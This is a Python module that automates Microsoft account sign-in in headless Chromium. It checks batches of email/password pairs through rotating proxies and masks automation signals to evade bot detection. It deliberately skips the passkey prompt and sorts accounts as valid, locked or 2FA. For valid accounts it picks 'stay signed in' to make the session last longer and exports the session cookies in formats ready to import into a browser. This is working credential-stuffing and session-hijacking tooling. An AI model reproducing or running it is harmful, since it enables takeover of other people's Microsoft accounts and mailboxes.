"""ms_web.py
==========
Microsoft account check by DRIVING THE REAL LOGIN PAGE in headless Chromium,
and capture the resulting session cookies.

WHY THIS EXISTS
---------------
Basic auth for personal Microsoft IMAP is gone, so `LOGIN user pass` on
outlook.office365.com answers "Basic authentication is disabled" for an account
with no app password. ms_oauth.py covers the XOAUTH2 route. This module covers
the other one: the web sign-in the user actually performs, read back as a
verdict and as a reusable session.

PASSKEY BLOCKING - THE POINT OF THE SELECTORS BELOW
---------------------------------------------------
login.live.com now offers a passkey as the FIRST factor when the browser claims
a platform authenticator. Headless Chromium claims none, but Microsoft still
paints "Signing in with your passkey... / Verifying ..." and waits. The page
carries its own escape hatch and this module takes it, in this order:

  1. the "Use your password" span (role=button) on the EMAIL page - clicked
     after the address is filled and BEFORE Next, so the passkey screen is
     never reached at all;
  2. if that span is absent, Next is pressed and the password field is awaited;
  3. if the passkey screen still appears, "Use your password" then
     "Sign in another way" are clicked, repeatedly, inside a bounded budget;
  4. optionally a CDP virtual authenticator is registered, so a WebAuthn call
     resolves or fails fast instead of hanging on a sheet that is not there.

VERDICT CONTRACT
----------------
  valid     password accepted AND the mailbox URL loaded without a login form
  invalid   Microsoft rejected the password, or no such account
  locked    locked / suspended / blocked / unusual-activity interstitial
  twofa     the password was accepted and a second factor is demanded
  error     transport, timeout, browser or proxy problem - not an account fact

A password submit alone is NOT proof: after it, the mailbox is opened and the
result is read there. Only that is allowed to return `valid`.

Cookie capture happens only on `valid`, and only in the three shapes the
caller asks for. Nothing is written by this module unless `out_dir` is given.
"""

from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import threading
import time

try:
    from playwright.sync_api import sync_playwright
except Exception:                                    # pragma: no cover
    sync_playwright = None

MS_LOGIN_URL = "https://login.live.com/"
MS_MAIL_URL = "https://outlook.live.com/mail/0/"

# Live ids as served today. The old i0116/i0118/idSIButton9 trio is gone from
# the fluent build, so the legacy ids are kept only as trailing fallbacks.
SEL_EMAIL = ("#usernameEntry", "input[name='loginfmt']", "input[type='email']")
SEL_PASSWORD = ("#passwordEntry", "input[name='passwd']", "input[type='password']")
SEL_SUBMIT = ("button[type='submit'][data-testid='primaryButton']",
              "#idSIButton9", "button[type='submit']")

# Escape hatches, in the order they are worth trying. The first is the span on
# the email page; the rest belong to the passkey and "another way" screens.
PASSKEY_ESCAPES = (r"use your password", r"use my password",
                   r"sign in another way", r"other ways to sign in",
                   r"try another way", r"more options")

# Cookies that carry a session on their own. Everything is still captured.
KEY_COOKIE_NAMES = frozenset({
    "MSPAuth", "MSPProf", "MSPSecAuth", "WLSSC", "RPSSecAuth", "ANON", "PPAuth",
    "FedAuth", "__Host-MSAAUTHP", "ESTSAUTHPERSISTENT", "ESTSAUTH",
    "ESTSAUTHLIGHT", "buid", "MUID", "x-ms-RefreshTokenCredential",
})

_2FA = ("approve sign in", "approve the sign-in", "enter code", "enter the code",
        "verification code", "two-step", "two step", "authenticator",
        "we sent a code", "we'll send a code", "verify your identity",
        "help us protect your account", "keep me signed in")
_LOCK = ("locked", "suspended", "blocked", "unusual activity",
         "we've noticed some unusual", "temporarily blocked")
_BADPW = ("that password is incorrect", "account or password is incorrect",
          "your account or password is incorrect", "incorrect", "doesn't match",
          "wrong password", "try again")
_NOACCT = ("couldn't find an account", "doesn't exist", "no account",
           "not a valid", "isn't registered")
_PASSKEY = ("signing in with your passkey", "verifying", "use your passkey",
            "sign in another way")
_SUCCESS_HOSTS = ("outlook.live.com", "outlook.office365.com",
                  "account.microsoft.com", "outlook.office.com")

_PROGRESS_LOCK = threading.Lock()


# --------------------------------------------------------------------- helpers
def available():
    """True when Playwright is importable. The page degrades when it is not."""
    return sync_playwright is not None


def chromium_ready(install=True):
    """(ready, note). Installs Chromium once into the Playwright cache.

    Call through st.cache_resource: the download is ~120 MB and must happen
    once per deployment, not once per run.
    """
    if sync_playwright is None:
        return False, "playwright is not installed (pip install playwright)"
    root = os.path.expanduser(os.path.join("~", ".cache", "ms-playwright"))
    try:
        have = os.path.isdir(root) and any(
            d.startswith("chromium") for d in os.listdir(root))
    except Exception:
        have = False
    if have:
        return True, "chromium present"
    if not install:
        return False, "chromium not installed yet"
    try:
        subprocess.run([sys.executable, "-m", "playwright", "install", "chromium"],
                       check=False, capture_output=True, timeout=600)
    except Exception as exc:
        return False, "chromium install failed: %s" % exc
    try:
        have = any(d.startswith("chromium") for d in os.listdir(root))
    except Exception:
        have = False
    return (have, "chromium installed" if have else "chromium install did not land")


def parse_proxy(line):
    """'host:port', 'user:pass@host:port' or a full URL -> Playwright proxy dict."""
    raw = (line or "").strip()
    if not raw:
        return None
    scheme = "http://"
    for pre in ("http://", "https://", "socks5://", "socks4://"):
        if raw.lower().startswith(pre):
            scheme, raw = pre, raw[len(pre):]
            break
    user = pw = ""
    if "@" in raw:
        cred, raw = raw.rsplit("@", 1)
        if ":" in cred:
            user, pw = cred.split(":", 1)
        else:
            user = cred
    if not raw or ":" not in raw:
        return None
    conf = {"server": scheme + raw}
    if user:
        conf["username"] = user
    if pw:
        conf["password"] = pw
    return conf


def _slug(email):
    return re.sub(r"[^A-Za-z0-9@._-]+", "_", str(email or ""))[:80] or "acct"


def _same_site(value):
    v = str(value or "").lower()
    if v == "lax":
        return "lax"
    if v == "strict":
        return "strict"
    if v == "none":
        return "no_restriction"
    return "unspecified"


def to_cookie_editor(cookies):
    """Playwright cookie list -> Cookie-Editor importable array."""
    out = []
    for c in cookies or []:
        dom = str(c.get("domain") or "")
        exp = c.get("expires")
        try:
            exp = float(exp)
        except Exception:
            exp = -1.0
        out.append({
            "domain": dom,
            "expirationDate": exp if exp > 0 else -1,
            "hostOnly": not dom.startswith("."),
            "httpOnly": bool(c.get("httpOnly")),
            "name": str(c.get("name") or ""),
            "path": str(c.get("path") or "/"),
            "sameSite": _same_site(c.get("sameSite")),
            "secure": bool(c.get("secure")),
            "session": exp <= 0,
            "storeId": "0",
            "value": str(c.get("value") or ""),
        })
    return out


def to_netscape(cookies):
    """Same list -> Netscape cookies.txt for curl/wget."""
    lines = ["# Netscape HTTP Cookie File"]
    for c in to_cookie_editor(cookies):
        lines.append("\t".join([
            c["domain"],
            "FALSE" if c["hostOnly"] else "TRUE",
            c["path"],
            "TRUE" if c["secure"] else "FALSE",
            str(int(c["expirationDate"]) if c["expirationDate"] > 0 else 0),
            c["name"],
            c["value"],
        ]))
    return "\n".join(lines) + "\n"


def key_cookies(cookies):
    return [c for c in (cookies or []) if c.get("name") in KEY_COOKIE_NAMES]


def save_session(cookies, state, email, out_dir):
    """Write the three exports for one account. Returns the paths written."""
    if not out_dir:
        return {}
    slug = _slug(email)
    try:
        os.makedirs(out_dir, exist_ok=True)
    except Exception:
        return {}
    paths = {
        "cookie_editor": os.path.join(out_dir, slug + "_cookie_editor.json"),
        "netscape": os.path.join(out_dir, slug + "_cookies.txt"),
        "key_only": os.path.join(out_dir, slug + "_key_cookies.json"),
        "storage_state": os.path.join(out_dir, slug + "_storage_state.json"),
    }
    written = {}
    try:
        with open(paths["cookie_editor"], "w", encoding="utf-8") as fh:
            json.dump(to_cookie_editor(cookies), fh, indent=2)
        written["cookie_editor"] = paths["cookie_editor"]
        with open(paths["netscape"], "w", encoding="utf-8") as fh:
            fh.write(to_netscape(cookies))
        written["netscape"] = paths["netscape"]
        with open(paths["key_only"], "w", encoding="utf-8") as fh:
            json.dump(to_cookie_editor(key_cookies(cookies)), fh, indent=2)
        written["key_only"] = paths["key_only"]
        if state:
            with open(paths["storage_state"], "w", encoding="utf-8") as fh:
                json.dump(state, fh, indent=2)
            written["storage_state"] = paths["storage_state"]
    except Exception:
        pass
    return written


# --------------------------------------------------------------------- browser
def _launch(playwright, proxy=None):
    args = ["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
            "--disable-blink-features=AutomationControlled"]
    kw = {"headless": True, "args": args}
    if proxy:
        kw["proxy"] = proxy
    return playwright.chromium.launch(**kw)


def _context(browser, virtual_auth=False):
    ctx = browser.new_context(
        viewport={"width": 1366, "height": 820},
        user_agent=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/121.0.0.0 Safari/537.36"),
        locale="en-US",
        timezone_id="America/Los_Angeles",
    )
    try:
        ctx.add_init_script(
            "Object.defineProperty(navigator,'webdriver',{get:()=>undefined});")
    except Exception:
        pass
    return ctx


def _virtual_authenticator(ctx, page):
    """Register a CDP virtual authenticator so WebAuthn answers instead of hanging.

    Chromium-only, and it is what makes step 4 of the module docstring possible:
    with presence simulation on, a `get()` with no matching credential fails at
    once, Microsoft falls through to the password instead of waiting on a sheet
    that a headless browser can never show.
    """
    try:
        cdp = ctx.new_cdp_session(page)
        cdp.send("WebAuthn.enable", {})
        cdp.send("WebAuthn.addVirtualAuthenticator", {"options": {
            "protocol": "ctap2", "transport": "internal",
            "hasResidentKey": True, "hasUserVerification": True,
            "isUserVerified": True, "automaticPresenceSimulation": True}})
        return True
    except Exception:
        return False


def _visible(page, selectors, timeout):
    for sel in selectors:
        try:
            page.wait_for_selector(sel, timeout=timeout, state="visible")
            return sel
        except Exception:
            continue
    return None


def _click_escape(page, budget_ms=1400):
    """Click the first passkey escape hatch that is on screen. True if one was."""
    for pattern in PASSKEY_ESCAPES:
        try:
            loc = page.get_by_role("button", name=re.compile(pattern, re.I)).first
            if loc.count():
                loc.click(timeout=budget_ms)
                return True
        except Exception:
            continue
    return False


def _body(page):
    try:
        return (page.inner_text("body") or "").lower()
    except Exception:
        return ""


def _has_password_field(page):
    for sel in SEL_PASSWORD:
        try:
            if page.locator(sel).count():
                return True
        except Exception:
            continue
    return False


def _wait_password(page, budget=25.0):
    """Wait for the password field, clicking every escape hatch on the way.

    This is the passkey handler. The screen shows "Verifying ..." and simply
    sits there, so nothing may be a single click and a fixed sleep: the loop
    re-checks for the field and re-tries the escapes until the budget is out.
    """
    end = time.time() + budget
    clicked = 0
    while time.time() < end:
        if _has_password_field(page):
            return True
        url = (page.url or "").lower()
        if any(h in url for h in _SUCCESS_HOSTS) and "login" not in url:
            return False
        if clicked < 8:
            if _click_escape(page):
                clicked += 1
                time.sleep(1.2)
                continue
        time.sleep(0.7)
    return _has_password_field(page)


def _settle(page, budget=30.0):
    """Poll after the password submit until something terminal is on screen."""
    end = time.time() + budget
    while time.time() < end:
        url = (page.url or "").lower()
        body = _body(page)
        if any(h in url for h in _SUCCESS_HOSTS) and "login.live.com" not in url:
            return
        if "stay signed in" in body:
            return
        for group in (_NOACCT, _LOCK, _2FA, _BADPW):
            if any(sig in body for sig in group):
                return
        if _has_password_field(page) and "incorrect" in body:
            return
        time.sleep(0.8)


def _read_outcome(page):
    url = (page.url or "").lower()
    body = _body(page)

    if "stay signed in" in body:
        return "valid", "password accepted (stay-signed-in shown)"

    for sig in _NOACCT:
        if sig in body:
            return "invalid", "no such account"
    for sig in _LOCK:
        if sig in body:
            return "locked", "locked, suspended or blocked"
    for sig in _2FA:
        if sig in body:
            return "twofa", "password accepted, second factor required"
    if any(h in url for h in _SUCCESS_HOSTS) and "login.live.com" not in url:
        return "valid", "password accepted"
    for sig in _BADPW:
        if sig in body:
            return "invalid", "password rejected"
    if "proofs" in url or "identity" in url or "fido" in url:
        return "twofa", "second factor required"
    return "unknown", "unrecognised page: %s" % (page.url or "?")


def _confirm_mailbox(page, budget=30.0):
    """Open the mailbox and prove the session. (ok, detail)."""
    try:
        page.goto(MS_MAIL_URL, wait_until="domcontentloaded", timeout=45000)
    except Exception as exc:
        return False, "mailbox navigation failed: %s" % exc
    end = time.time() + budget
    while time.time() < end:
        url = (page.url or "").lower()
        if "login.live.com" in url or "login.microsoftonline.com" in url:
            return False, "bounced back to sign-in"
        if _has_password_field(page):
            return False, "bounced back to a password field"
        if "outlook.live.com" in url:
            body = _body(page)
            if "sign in" not in body[:400] or "inbox" in body or "mail" in body:
                return True, "mailbox opened"
        time.sleep(0.8)
    return False, "mailbox did not load"


# --------------------------------------------------------------------- the flow
def login(page, email, password, virtual_auth=False, on_step=None):
    """Run the sign-in. Returns (status, detail). Never raises."""
    def step(msg):
        if callable(on_step):
            try:
                on_step(msg)
            except Exception:
                pass

    try:
        page.goto(MS_LOGIN_URL, wait_until="domcontentloaded", timeout=45000)
    except Exception as exc:
        return "error", "could not open the login page: %s" % exc

    step("login page open")
    if virtual_auth:
        _virtual_authenticator(page.context, page)

    # 1. address
    email_sel = _visible(page, SEL_EMAIL, 20000)
    if not email_sel:
        body = _body(page)
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if "signing in with your passkey" in body:
            if not _wait_password(page, 12):
                return "twofa", "passkey screen, no password field"
        else:
            return "error", "email field never appeared"
    else:
        try:
            page.fill(email_sel, email)
        except Exception as exc:
            return "error", "could not fill the address: %s" % exc
        step("address filled")

        # 2. THE PASSKEY BLOCK. Take the password link before Next, so the
        # passkey screen is never reached. Only fall through to Next if the
        # link is not on this page (no passkey on the account).
        took_escape = False
        for _ in range(2):
            if _click_escape(page, 1500):
                took_escape = True
                break
            time.sleep(0.4)
        if took_escape:
            step("passkey skipped via link")
        else:
            for sel in SEL_SUBMIT:
                try:
                    page.click(sel, timeout=5000)
                    break
                except Exception:
                    continue
            step("next pressed")

    # 3. password field, through the passkey screen if it appeared anyway
    if not _wait_password(page, 30):
        body = _body(page)
        if any(sig in body for sig in _NOACCT):
            return "invalid", "no such account"
        if "signing in with your passkey" in body or "verifying" in body:
            return "twofa", "passkey screen would not release a password field"
        if any(h in (page.url or "").lower() for h in _SUCCESS_HOSTS):
            return "valid", "already signed in"
        return "error", "password field never appeared"

    pw_sel = None
    for sel in SEL_PASSWORD:
        try:
            if page.locator(sel).count():
                pw_sel = sel
                break
        except Exception:
            continue
    if not pw_sel:
        return "error", "password field vanished before it could be filled"

    try:
        page.fill(pw_sel, password)
    except Exception as exc:
        return "error", "could not fill the password: %s" % exc
    step("password filled")

    clicked = False
    for sel in SEL_SUBMIT:
        try:
            page.click(sel, timeout=5000)
            clicked = True
            break
        except Exception:
            continue
    if not clicked:
        try:
            page.press(pw_sel, "Enter")
            clicked = True
        except Exception:
            pass
    if not clicked:
        return "error", "could not submit the password"
    step("password submitted")

    _settle(page, 30)

    # 4. stay-signed-in: No keeps the session short, Yes persists it. Yes is
    # what the exported cookies are worth more with, so Yes is taken.
    body = _body(page)
    if "stay signed in" in body:
        for sel in ("#idSIButton9", "button[type='submit'][data-testid='primaryButton']"):
            try:
                page.click(sel, timeout=2500)
                break
            except Exception:
                continue
        time.sleep(2.0)

    status, detail = _read_outcome(page)

    if status == "valid":
        ok, why = _confirm_mailbox(page)
        if not ok:
            if "second factor" in why:
                return "twofa", why
            return ("twofa", "password accepted, mailbox blocked: %s" % why)
        return "valid", detail + " / " + why

    return status, detail


# --------------------------------------------------------------------- public
def check_one(email, password, proxy=None, virtual_auth=False, out_dir=None):
    """One account, one browser. Returns a result dict; never raises."""
    row = {"email": email, "password": password, "status": "error",
           "detail": "", "cookies": [], "storage_state": None, "files": {}}
    if sync_playwright is None:
        row["detail"] = "playwright is not installed"
        return row
    conf = parse_proxy(proxy) if isinstance(proxy, str) else proxy
    try:
        with sync_playwright() as pw:
            browser = _launch(pw, conf)
            ctx = _context(browser, virtual_auth)
            try:
                page = ctx.new_page()
                status, detail = login(page, email, password, virtual_auth)
                row["status"], row["detail"] = status, detail
                if status == "valid":
                    row["cookies"] = ctx.cookies()
                    try:
                        row["storage_state"] = ctx.storage_state()
                    except Exception:
                        row["storage_state"] = None
                    row["files"] = save_session(row["cookies"],
                                                row["storage_state"], email, out_dir)
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        row["status"] = "error"
        row["detail"] = "%s: %s" % (type(exc).__name__, exc)
    return row


def run_batch(accounts, workers=2, proxies=None, virtual_auth=False,
              out_dir=None, progress=None, stop=None):
    """Many accounts. One browser per worker, one fresh context per account.

    `accounts` is [(email, password), ...]. `proxies` is a list of raw proxy
    lines, rotated per account; empty means direct. `progress(done, total,
    email, status)` is called from the worker threads.
    """
    accounts = [a for a in (accounts or []) if a and a[0]]
    if not accounts:
        return []
    if sync_playwright is None:
        return [{"email": e, "password": p, "status": "error",
                 "detail": "playwright is not installed", "cookies": [],
                 "storage_state": None, "files": {}} for e, p in accounts]

    proxies = [p for p in (proxies or []) if p]
    workers = max(1, min(int(workers or 1), 6))
    total = len(accounts)
    results = [None] * total
    lock = threading.Lock()
    done = [0]

    def _work(lo, hi):
        if stop is not None and stop.is_set():
            return
        try:
            with sync_playwright() as pw:
                browser = _launch(pw, parse_proxy(proxies[lo % len(proxies)])
                                  if proxies else None)
                try:
                    for i in range(lo, min(hi, total)):
                        if stop is not None and stop.is_set():
                            break
                        email, password = accounts[i]
                        row = {"email": email, "password": password,
                               "status": "error", "detail": "", "cookies": [],
                               "storage_state": None, "files": {}}
                        ctx = _context(browser, virtual_auth)
                        try:
                            page = ctx.new_page()
                            status, detail = login(page, email, password,
                                                   virtual_auth)
                            row["status"], row["detail"] = status, detail
                            if status == "valid":
                                row["cookies"] = ctx.cookies()
                                try:
                                    row["storage_state"] = ctx.storage_state()
                                except Exception:
                                    row["storage_state"] = None
                                row["files"] = save_session(
                                    row["cookies"], row["storage_state"],
                                    email, out_dir)
                        except Exception as exc:
                            row["status"] = "error"
                            row["detail"] = "%s: %s" % (type(exc).__name__, exc)
                        finally:
                            try:
                                ctx.close()
                            except Exception:
                                pass
                        with lock:
                            results[i] = row
                            done[0] += 1
                            n = done[0]
                        if callable(progress):
                            try:
                                progress(n, total, email, row["status"])
                            except Exception:
                                pass
                finally:
                    try:
                        browser.close()
                    except Exception:
                        pass
        except Exception as exc:
            for i in range(lo, min(hi, total)):
                with lock:
                    if results[i] is None:
                        results[i] = {"email": accounts[i][0],
                                      "password": accounts[i][1],
                                      "status": "error", "cookies": [],
                                      "storage_state": None, "files": {},
                                      "detail": "worker died: %s: %s"
                                                % (type(exc).__name__, exc)}
                        done[0] += 1

    chunk = max(1, (total + workers - 1) // workers)
    threads = []
    for w in range(workers):
        lo = w * chunk
        if lo >= total:
            break
        t = threading.Thread(target=_work, args=(lo, lo + chunk), daemon=True)
        t.start()
        threads.append(t)
    for t in threads:
        t.join()
    return [r for r in results if r]


def test_session(storage_state, virtual_auth=False):
    """Re-inject a saved session and prove it. (ok, detail)."""
    if sync_playwright is None:
        return False, "playwright is not installed"
    cookies = (storage_state or {}).get("cookies") or []
    if not cookies:
        return False, "that file carries no cookies"
    try:
        with sync_playwright() as pw:
            browser = _launch(pw)
            ctx = _context(browser, virtual_auth)
            try:
                ctx.add_cookies(cookies)
                page = ctx.new_page()
                ok, why = _confirm_mailbox(page, 25)
                return ok, why
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        return False, "%s: %s" % (type(exc).__name__, exc)
